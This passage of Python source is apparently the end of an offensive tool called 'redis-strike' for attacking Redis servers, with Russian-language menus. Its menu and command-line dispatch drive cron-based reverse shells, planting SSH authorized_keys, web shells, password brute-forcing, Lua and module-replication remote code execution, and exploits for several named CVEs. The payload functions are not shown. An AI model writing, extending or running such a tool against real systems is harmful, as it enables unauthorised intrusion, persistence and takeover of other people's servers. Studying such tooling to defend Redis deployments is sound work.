    parser.add_argument("--cron", metavar="CMD", help="записать cron с командой")
    parser.add_argument("--ssh", action="store_true", help="записать authorized_keys")
    parser.add_argument("--brute", nargs="?", const="", default=None,
                        help="подобрать пароль (опционально путь к словарю)")
    parser.add_argument("--auto", action="store_true", help="прогнать все векторы")
    return parser.parse_args()


def menu(t: Target) -> None:
    while True:
        print()
        hr("redis-strike")
        print(f"  цель: {t.label() if t.host else _c('33', 'не выбрана')}")
        print("  0) подключиться / сменить цель")
        print("  1) информация и проверка векторов")
        print("  2) cron -> reverse shell / beacon")
        print("  3) SSH authorized_keys")
        print("  4) веб-шелл")
        print("  5) CVE-2022-0543 (Lua RCE)")
        print("  6) replication RCE (MODULE LOAD)")
        print("  7) подбор пароля")
        print("  8) произвольная Redis-команда")
        print("  9) автопрогон")
        print(" 10) CVE-2025-49844 (RediShell, Lua UAF)")
        print(" 11) CVE-2025-32023 (HyperLogLog OOB PoC)")
        print(" 12) CVE-2024-31449 (bit.tohex DoS)")
        print(" 13) CVE-2026-66373 (stream NACK double free)")
        print("  q) выход")
        try:
            choice = input(_c("36", "выбор: ")).strip().lower()
        except (EOFError, KeyboardInterrupt):
            print()
            return

        if choice == "0":
            t.disconnect()
            t.host = ask("IP / host", t.host)
            if not t.host:
                continue
            t.port = int(ask("порт", str(t.port)) or t.port)
            t.username = ask("ACL логин", t.username) or "default"
            password = ask_secret("пароль (Enter = без пароля)")
            t.password = password
            t.connect()
            if t.redis is None and ask("подобрать пароль? y/N", "n").lower() in ("y", "yes", "д", "да"):
                action_brute(t)
        elif choice == "1":
            action_info(t)
        elif choice == "2":
            action_cron(t)
        elif choice == "3":
            if t.ensure():
                action_ssh(t)
        elif choice == "4":
            action_webshell(t)
        elif choice == "5":
            action_lua(t)
        elif choice == "6":
            action_replication(t)
        elif choice == "7":
            action_brute(t)
        elif choice == "8":
            r = t.ensure()
            if r:
                raw = ask("команда (например: INFO keyspace)")
                if raw:
                    try:
                        print(to_text(r.cmd(*raw.split())))
                    except RespError as exc:
                        bad(str(exc))
        elif choice == "9":
            action_auto(t)
        elif choice == "10":
            action_redishell(t)
        elif choice == "11":
            action_hll(t)
        elif choice == "12":
            action_bit(t)
        elif choice == "13":
            action_stream_uaf(t)
        elif choice in ("q", "quit", "exit", "й"):
            t.disconnect()
            return
        else:
            bad("нет такого пункта")


def main() -> int:
    args = parse_args()
    banner()

    t = Target(port=args.port, username=args.username, password=args.password,
               lhost=args.lhost, revport=args.revport, module_path=args.module)

    if args.host:
        t.host = args.host
        if args.brute is not None:
            action_brute(t)
            return 0
        if not t.connect():
            return 1
        if args.info:
            action_info(t)
            return 0
        if args.lua:
            success, _ = action_lua(t, args.lua)
            return 0 if success else 1
        if args.cron:
            results = write_cron(t.redis, args.cron)
            return 0 if any(r[1] for r in results) else 1
        if args.ssh:
            results = action_ssh(t)
            return 0 if any(item[1] for item in results) else 1
        if args.replicate:
            return 0 if action_replication(t) else 1
        if args.redishell is not None:
            return 0 if action_redishell(t, args.redishell or None, force=True) else 1
        if args.hll:
            return 0 if action_hll(t, force=True) else 1
        if args.bit:
            return 0 if action_bit(t, force=True) else 1
        if args.stream_fetch:
            return 0 if action_stream_fetch(t, args.stream_fetch) else 1
        if args.stream_calibrate:
            binary, libc = args.stream_calibrate
            if libc in ("-", ""):
                libc = ""
            return 0 if action_stream_calibrate(t, binary, libc,
                                                label=os.path.basename(binary)) else 1
        if args.stream is not None or args.stream_dry:
            return 0 if action_stream_uaf(t, args.stream or None,
                                          dry_run=args.stream_dry, force=True) else 1
        if args.auto:
            action_auto(t)
            return 0

    if not t.host:
        print(f"  {_c('36', 'цель не задана')}")
    menu(t)
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\nвыход")
        sys.exit(130)
